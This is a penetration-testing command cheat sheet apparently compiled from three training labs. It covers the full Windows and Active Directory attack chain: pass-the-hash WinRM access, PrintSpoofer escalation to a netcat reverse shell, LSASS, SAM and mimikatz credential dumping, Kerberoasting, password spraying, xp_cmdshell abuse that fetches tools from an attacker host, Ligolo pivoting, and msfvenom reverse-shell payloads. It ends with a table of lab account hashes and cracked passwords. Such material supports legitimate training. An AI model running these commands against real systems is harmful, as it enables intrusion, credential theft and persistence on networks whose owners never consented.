Here's a consolidated command reference drawn from all three labs.

## Reconnaissance

```bash
# port scan
nmap -sV -p- --min-rate 5000 <target>

# web directory bruteforce
feroxbuster -u http://<target>:8000 -s 200 -t 200
```

---

## Initial Access

```bash
# winrm shell
evil-winrm -i <target> -u '<user>' -p '<password>'

# winrm shell via NTLM hash (Pass-the-Hash)
evil-winrm -i <target> -u '<user>' -H '<ntlm_hash>'

# ssh
ssh <user>@<target>
```

---

## Privilege Escalation (SeImpersonatePrivilege)

```powershell
# check privileges
whoami /priv

# check if spoolsv is running
ps | findstr spoolsv
```

```bash
# upload tools via evil-winrm
upload ~/Tools/PrintSpoofer64.exe
upload ~/Tools/nc64.exe
```

```powershell
# trigger SYSTEM shell via PrintSpoofer
.\PrintSpoofer64.exe -c "nc64.exe <kali_ip> <port> -e powershell"
```

```bash
# catch the shell
rlwrap nc -nlvp <port>
```

---

## Post-Exploitation (Local)

```powershell
# add user to local admins (persistence)
net localgroup Administrators <user> /add

# enumerate local users
net user

# enumerate domain users
net user /domain

# check powershell history
(Get-PSReadlineOption).HistorySavePath
type C:\Users\<user>\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt
```

---

## Credential Dumping

```bash
# dump LSASS creds via nxc lsassy module
nxc smb <target> -u '<user>' -p '<password>' -M lsassy

# dump LSASS with local auth flag
nxc smb <target> -u '<user>' -p '<password>' --local-auth -M lsassy

# dump SAM via secretsdump (remote)
impacket-secretsdump <domain>/<user>:"<password>"@<target>

# dump SAM from downloaded files (offline)
impacket-secretsdump -sam SAM -system SYSTEM LOCAL
```

```powershell
# download SAM + SYSTEM from windows.old (MS02 lab A trick)
download C:\windows.old\Windows\System32\SAM
download C:\windows.old\Windows\System32\SYSTEM
```

```powershell
# run mimikatz for logon passwords
.\mimikatz.exe
privilege::debug
sekurlsa::logonpasswords
```

---

## Hash Cracking

```bash
# crack NTLM hashes (mode 1000)
hashcat -m 1000 hashes.txt /usr/share/wordlists/rockyou.txt --quiet

# crack Kerberos TGS hashes / Kerberoasting (mode 13100)
hashcat -m 13100 spn_hash.hash /usr/share/wordlists/rockyou.txt --quiet

# online MD5 cracking (used in Lab C)
# https://hashes.com/en/decrypt/hash
```

---

## Kerberoasting

```bash
# request TGS tickets for all SPNs (prompts for password)
impacket-GetUserSPNs -request -dc-ip <dc_ip> <domain>/<user>

# with password inline
impacket-GetUserSPNs -request -dc-ip <dc_ip> <domain>/<user>:"<password>"
```

---

## Lateral Movement

```bash
# password / hash spray against WinRM (multiple targets)
nxc winrm <ip1> <ip2> -u users.txt -p password.txt -t 100 --continue-on-success

# hash spray against WinRM
nxc winrm <ip1> <ip2> -u users.txt -H hashes.txt -t 100 --continue-on-success

# local auth flag (for local accounts)
nxc winrm <target> -u users.txt -H hashes.txt --local-auth --continue-on-success
```

---

## MSSQL Abuse (Lab B)

```bash
# connect to MSSQL with domain creds
impacket-mssqlclient <domain>/<user>:<password>@<target> -windows-auth
```

```sql
-- enable xp_cmdshell
EXEC sp_configure 'show advanced options', 1;
RECONFIGURE;
EXEC sp_configure 'xp_cmdshell', 1;
RECONFIGURE;

-- run OS commands
EXEC xp_cmdshell 'whoami /priv';

-- download files via curl through xp_cmdshell
EXEC xp_cmdshell 'powershell -c "curl.exe http://<ip>:<port>/PrintSpoofer64.exe -o C:\Users\Public\PrintSpoofer64.exe"';

-- trigger PrintSpoofer via xp_cmdshell
EXEC xp_cmdshell 'C:\Users\Public\PrintSpoofer64.exe -c "nc64.exe <ip> <port> -e powershell"';
```

---

## Pivoting (Ligolo-ng)

```bash
# start proxy on kali
sudo ligolo-proxy -selfcert

# in ligolo console — select session, create interface, start tunnel, add route
session
interface_create --name ligolo
start
route_add --name ligolo --route 10.10.x.0/24

# add port forward listener (for files/shells through tunnel)
listener_add --addr 0.0.0.0:<port> --to 127.0.0.1:<port>
```

```powershell
# run agent on target (connects back to kali)
.\agent.exe -connect <kali_ip>:11601 -ignore-cert
```

---

## Payload Generation

```bash
# generate reverse shell exe with msfvenom
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<kali_ip> LPORT=<port> -f exe -o payload.exe
```

---

## SQLite DB Extraction (Lab C)

```bash
# download exposed DB file
wget http://<target>:8000/partner/db

# read/parse DB content
sqlite3 db
.tables
SELECT * FROM <table>;
```

---

### Quick Reference — Common NTLM Hashes Seen

| Account            | Hash          | Plaintext    |
| ------------------ | ------------- | ------------ |
| MS01\Administrator | `3c4495bb...` | `December31` |
| web_svc            | `53e93816...` | `Diamond1`   |
| sql_svc            | (TGS cracked) | `Dolphin1`   |
| support            | `d9358122...` | `Freedom1`   |
| tom_admin          | `4979d69d...` | —            |
| celia.almeda       | `e728ecba...` | —            |